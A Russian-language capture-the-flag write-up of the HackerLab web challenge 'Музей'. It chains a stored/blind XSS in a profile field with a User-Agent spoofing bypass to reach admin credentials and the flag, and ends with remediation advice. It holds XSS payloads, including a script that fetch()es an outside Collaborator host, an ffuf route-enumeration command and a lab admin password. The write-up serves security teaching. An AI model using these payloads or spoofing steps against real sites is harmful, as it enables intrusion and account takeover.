# HackerLab — Web: Музей

<table>
<tr><td><b>Категория</b></td><td>Web</td></tr>
<tr><td><b>Легенда</b></td><td>Администрация музея такая душная, проверяют абсолютно всё</td></tr>
<tr><td><b>Класс уязвимости</b></td><td>Broken Access Control через доверие к заголовку <code>User-Agent</code>; Stored/Blind XSS использован как разведывательный инструмент</td></tr>
<tr><td><b>CWE</b></td><td>CWE-79, CWE-290, CWE-345</td></tr>
<tr><td><b>Цель</b></td><td><code>62.173.140.174:16117</code></td></tr>
<tr><td><b>Инструменты</b></td><td>Burp Suite (Proxy, HTTP history, Collaborator), ffuf, python3 http.server, браузер</td></tr>
</table>

---

## Оглавление

1. [Краткое summary](#краткое-summary)
2. [Методология и карта MITRE ATT&CK](#методология-и-карта-mitre-attck)
3. [Разведка приложения](#1-разведка-приложения)
4. [Поиск скрытых маршрутов через ffuf](#2-поиск-скрытых-маршрутов-через-ffuf)
5. [Подтверждение XSS в поле Profile name](#3-подтверждение-xss-в-поле-profile-name)
6. [Проверка исходящих HTTP-запросов на локальном сервере](#4-проверка-исходящих-http-запросов-на-локальном-сервере)
7. [Перехват бота через Burp Collaborator](#5-перехват-бота-через-burp-collaborator)
8. [Обход 403 на /documents подменой User-Agent](#6-обход-403-на-documents-подменой-user-agent)
9. [Вход под админом](#7-вход-под-админом)
10. [Разбор уязвимостей](#разбор-уязвимостей)
11. [Рекомендации по устранению](#рекомендации-по-устранению)
12. [Выводы](#выводы)

---

## Краткое summary

Цель — сайт-музей на Flask с личным кабинетом: регистрация, вход, профиль с единственным полем `Profile name` и пустая галерея. Легенда прямо намекает, что «администрация проверяет всё» — внутри приложения действительно есть бот-«администратор» на headless-браузере, который периодически открывает профили пользователей.

Очевидный вектор атаки — классический XSS в поле профиля — действительно существует, но сама по себе флаг не даёт. Сессия бота защищена `HttpOnly`-кукой, а `/admin` для анонимного бота закрыт. XSS используется не для кражи куки, а как **разведывательный инструмент**[^1] — через него удалось заставить внутреннего бота обратиться на Burp Collaborator и тем самым узнать его `User-Agent` (`HeadlessChrome`). Этот `User-Agent` оказался секретным ключом, которым защищён скрытый маршрут `/documents` (найденный перебором через ffuf). Маршрут отдаёт 403 всем, кроме запросов с точным значением заголовка бота. Файл по `/documents` содержит креды администратора, вход под которыми открывает `/admin` и флаг.

[^1]: Здесь XSS используется не для прямой кражи данных жертвы, а как **blind/stored XSS** — payload выполняется в браузере другого участника (бота), и атакующий не видит результат напрямую в своём браузере, а узнаёт о срабатывании только по внешнему каналу (в данном случае — по входящим запросам на Burp Collaborator).

---

## Методология и карта MITRE ATT&CK

| №   | Шаг                                                         | Тактика (Tactic)        | Техника (Technique)                                                                                       |
| --- | ----------------------------------------------------------- | ----------------------- | --------------------------------------------------------------------------------------------------------- |
| 1   | Разведка приложения: вход, профиль, перехват трафика в Burp | Reconnaissance (TA0043) | [T1592.002 — Gathering Victim Host Information: Software](https://attack.mitre.org/techniques/T1592/002/) |
| 2   | Перебор скрытых путей через ffuf по словарю                 | Reconnaissance (TA0043) | [T1595.003 — Active Scanning: Wordlist Scanning](https://attack.mitre.org/techniques/T1595/003/)          |
| 3   | Инъекция и исполнение XSS-payload'а в поле Profile name     | Initial Access (TA0001) | [T1190 — Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)                   |
| 4   | Получение отклика от внутреннего бота через Collaborator    | Exfiltration (TA0010)   | [T1567 — Exfiltration Over Web Service](https://attack.mitre.org/techniques/T1567/)                       |
| 5   | Обход 403 на /documents подменой заголовка User-Agent       | Initial Access (TA0001) | [T1190 — Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)                   |
| 6   | Вход администратором и чтение флага на /admin               | Collection (TA0009)     | [T1213 — Data from Information Repositories](https://attack.mitre.org/techniques/T1213/)                  |

---

## 1. Разведка приложения

**MITRE ATT&CK:** TA0043 Reconnaissance → T1592.002 Gathering Victim Host Information: Software

Вход под тестовым пользователем `pablo`.

![Форма логина с пользователем pablo](images/01-login-pablo.png)

На странице профиля — единственное поле `Profile name` и блок `Live Preview`, в котором значение поля рендерится повторно. Такое «двойное отображение» пользовательского ввода — типичный кандидат на инъекцию.

![Страница Your Profile: поле Profile name и Live Preview со значением pablo_1](images/02-profile-live-preview.png)

В Burp HTTP history виден запрос `POST /profile` с телом `profile_name=pablo_1` и cookie `session=...` — значение поля передаётся обычным form-полем, без токенов и подписи.

![Burp HTTP history: POST /profile, тело profile_name=pablo_1, cookie session](images/03-burp-history-post-profile.png)

---

## 2. Поиск скрытых маршрутов через ffuf

**MITRE ATT&CK:** TA0043 Reconnaissance → T1595.003 Active Scanning: Wordlist Scanning

Видимые страницы (`/login`, `/register`, `/profile`, `/gallery`, `/admin`) не исчерпывают приложение, поэтому фаззим по словарю `common.txt` с явным включением кодов `403` в фильтр ответов — без этого защищённые маршруты останутся незамеченными.

```bash
ffuf -u http://62.173.140.174:16117/FUZZ \
     -w /usr/share/wfuzz/wordlist/general/common.txt \
     -mc 200,301,302,403 -t 40
```

![Результаты ffuf: admin и documents - 403, login/register - 200, profile/logout - 302](images/04-ffuf-hidden-routes.png)

Помимо уже известного `/admin`, перебор обнаружил `/documents` — маршрут, на который нет ни одной ссылки в интерфейсе и который тоже выдает `403`.

---

## 3. Подтверждение XSS в поле Profile name

**MITRE ATT&CK:** TA0001 Initial Access → T1190 Exploit Public-Facing Application

В поле `Profile name` вставлен базовый PoC для XSS: `<script>alert(1)</script>`.

![Поле Profile name с тестовым payload-ом alert(1)](images/05-profile-xss-payload-alert.png)

После обновления значение исполняется как код, браузер показывает диалог `alert`, что подтверждает отсутствие экранирования пользовательского ввода.

![Сработавший диалог alert с текстом 1](images/06-xss-alert-popup.png)

---

## 4. Проверка исходящих HTTP-запросов на локальном сервере

**MITRE ATT&CK:** TA0043 Reconnaissance → T1592.002 Gathering Victim Host Information: Software

Перед проверкой взаимодействия с внутренним ботом необходимо убедиться, что внедрённый HTML-код инициирует исходящие HTTP-запросы. Для этого был поднят локальный HTTP-сервер:

```bash
python3 -m http.server 8000
```

![Запуск локального HTTP-сервера на порту 8000](images/07-local-http-server-start.png)

В поле `Profile name` вставлен payload с внешним ресурсом:

```html
<img src="http://127.0.0.1:8000/test">
```

![Поле Profile name с img-пейлоадом, указывающим на локальный сервер](images/08-profile-img-oob-payload.png)

Лог сервера фиксирует входящие запросы на подставленные пути. Подтверждение того, что значение поля рендерится как HTML и подгружает внешние ресурсы без какой-либо фильтрации.

![Лог локального http.server с входящими GET-запросами](images/09-http-server-log-requests.png)

---

## 5. Перехват визита бота через Burp Collaborator

**MITRE ATT&CK:** TA0010 Exfiltration → T1567 Exfiltration Over Web Service

В Burp открыта вкладка Collaborator и сгенерирован уникальный домен для приёма внешних взаимодействий.

![Пустая вкладка Burp Collaborator перед генерацией payload-а](images/10-burp-collaborator-empty.png)

В поле `Profile name` вставлен payload, отправляющий запрос на этот домен при каждом рендеринге страницы:

```html
<script>fetch("http://tgdlegyiedg1wbz29lx3qci2htnkbiz7.oastify.com")</script>
```

![Поле Profile name с fetch-пейлоадом на Collaborator-домен](images/11-profile-fetch-oastify-payload.png)

Через некоторое время во вкладке появляется серия HTTP-взаимодействий с одного и того же IP. В деталях одного из запросов виден заголовок `User-Agent: ... Chrome/145.0.0.0 ... HeadlessChrome`, а также `Origin`/`Referer: http://localhost:5000/`. Это и есть внутренний бот-«администратор», который регулярно открывает профили пользователей и выполнил внедрённый скрипт.

![Список интеракций Collaborator и заголовки запроса с User-Agent HeadlessChrome](images/12-burp-collaborator-bot-useragent.png)

---

## 6. Обход 403 на /documents подменой User-Agent

**MITRE ATT&CK:** TA0001 Initial Access → T1190 Exploit Public-Facing Application

Включаем Intercept, переходим вновь по маршруту `/documents`. Подменяем `User-Agent` на найденную строку `User-Agent: ... Chrome/145.0.0.0 ... HeadlessChrome` и отправляем дальше.

![Запрос GET /documents в Burp с заголовком User-Agent бота (HeadlessChrome)](images/13-burp-intercept-documents-bot-ua.png)

С этим заголовком сервер больше не отвечает `403` — маршрут отдаёт содержимое `/documents` с учётными данными администратора.

![Страница /documents с текстом admin:nfjdhwbwjdisnsgauaddgd](images/14-browser-documents-credentials.png)

---

## 7. Вход под админом

**MITRE ATT&CK:** TA0009 Collection → T1213 Data from Information Repositories

Наконец креды были использованы для входа через обычную форму `/login`.

![Форма логина с именем пользователя admin](images/15-login-admin.png)

После входа в навигации появляется пункт `Admin`, переходим на него. Флаг получен!

![Admin Panel: поздравление и замаскированный флаг CODEBY{...}](images/16-admin-panel-flag.png)

---

## Разбор уязвимостей

<table>
<tr><td colspan="2"><b>Уязвимость 1. Stored/Blind XSS в поле Profile name</b></td></tr>
<tr><td><b>CWE</b></td><td><a href="https://cwe.mitre.org/data/definitions/79.html">CWE-79</a> — Improper Neutralization of Input During Web Page Generation (XSS)</td></tr>
<tr><td><b>Точка входа</b></td><td><code>POST /profile</code>, параметр <code>profile_name</code></td></tr>
<tr><td><b>Корневая причина</b></td><td>Значение поля выводится в HTML без экранирования, причём отображается не только у самого пользователя, но и во внутреннем интерфейсе, который периодически открывает бот-«администратор»</td></tr>
<tr><td><b>Серьёзность</b></td><td>Medium (сама по себе кража сессии невозможна из-за <code>HttpOnly</code>, но уязвимость стала ключевым разведывательным звеном цепочки)</td></tr>
<tr><td colspan="2"><b>Уязвимость 2. Обход контроля доступа через доверие к заголовку User-Agent</b></td></tr>
<tr><td><b>CWE</b></td><td><a href="https://cwe.mitre.org/data/definitions/290.html">CWE-290</a> — Authentication Bypass by Spoofing (родительский: <a href="https://cwe.mitre.org/data/definitions/345.html">CWE-345</a> — Insufficient Verification of Data Authenticity)</td></tr>
<tr><td><b>Точка входа</b></td><td><code>GET /documents</code> — заголовок запроса <code>User-Agent</code></td></tr>
<tr><td><b>Корневая причина</b></td><td>Доступ к внутреннему файлу разрешается по точному совпадению клиентского заголовка <code>User-Agent</code> со строкой бота, вместо серверной аутентификации/авторизации</td></tr>
<tr><td><b>Серьёзность</b></td><td>Critical</td></tr>
<tr><td colspan="2"><b>Итоговая классификация</b></td></tr>
<tr><td><b>OWASP Top 10 (2021)</b></td><td>A01:2021 — Broken Access Control (при участии A03:2021 — Injection через XSS)</td></tr>
<tr><td><b>Ориентировочный уровень</b></td><td>Critical: связка двух находок привела к полной компрометации учётной записи администратора</td></tr>
<tr><td><b>Воздействие</b></td><td>Атакующий деанонимизировал внутреннего бота через XSS, получил по этому признаку доступ к файлу с учётными данными администратора и полностью скомпрометировал административную панель</td></tr>
</table>

---

## Рекомендации по устранению

1. **Экранировать пользовательский ввод при выводе.** Значение `profile_name` должно проходить HTML-экранирование (или рендериться как текст, а не как разметка) везде, где оно отображается, в т. ч. в интерфейсах служебных ботов.
2. **Не использовать User-Agent как механизм авторизации.** Это клиентский заголовок, который подделывается достаточно тривиально; доступ к `/documents` должен проверяться по серверной сессии/роли, а сам файл с учётными данными администратора не должен быть доступен через HTTP вовсе.
3. **Изолировать внутреннего бота от результатов XSS.** Если бот обязан просматривать пользовательский контент, его сетевой доступ должен быть ограничен (без исходящих запросов во внешний интернет), а Content-Security-Policy — запрещать `script-src`/`connect-src` на сторонние домены.
4. **Не хранить секреты в файлах, достижимых по HTTP.** Credentials администратора должны храниться вне веб-корня приложения или в защищённом хранилище секретов, а не в файле, отдаваемом веб-сервером.

---

## Выводы

Цепочка держится на связке двух самостоятельных недочётов. Перебор через ffuf с учётом кода `403` в фильтре обнаружил скрытый маршрут `/documents`, защищённый не авторизацией, а сравнением заголовка `User-Agent` — то есть секретом, который достаточно один раз узнать. Узнать его напрямую было нельзя, поэтому использован найденный заранее Stored XSS в поле профиля. Payload с `fetch()` на Burp Collaborator был исполнен не атакующим, а внутренним ботом-«администратором», и именно в его исходящем запросе раскрылся нужный `User-Agent`. Подстановка этого значения обощла защиту `/documents`, выдавшего credentials администратора, а вход под ними открыл `/admin` и флаг. Уязвимость (XSS) здесь это не конечная цель, а инструмент разведки для настоящего обхода контроля доступа.

---

> ⚠️ Материал подготовлен в учебных целях по заданию с платформы HackerLab. Маппинг на MITRE ATT&CK приведён для иллюстрации методологии и не подразумевает атаку на реальную инфраструктуру.
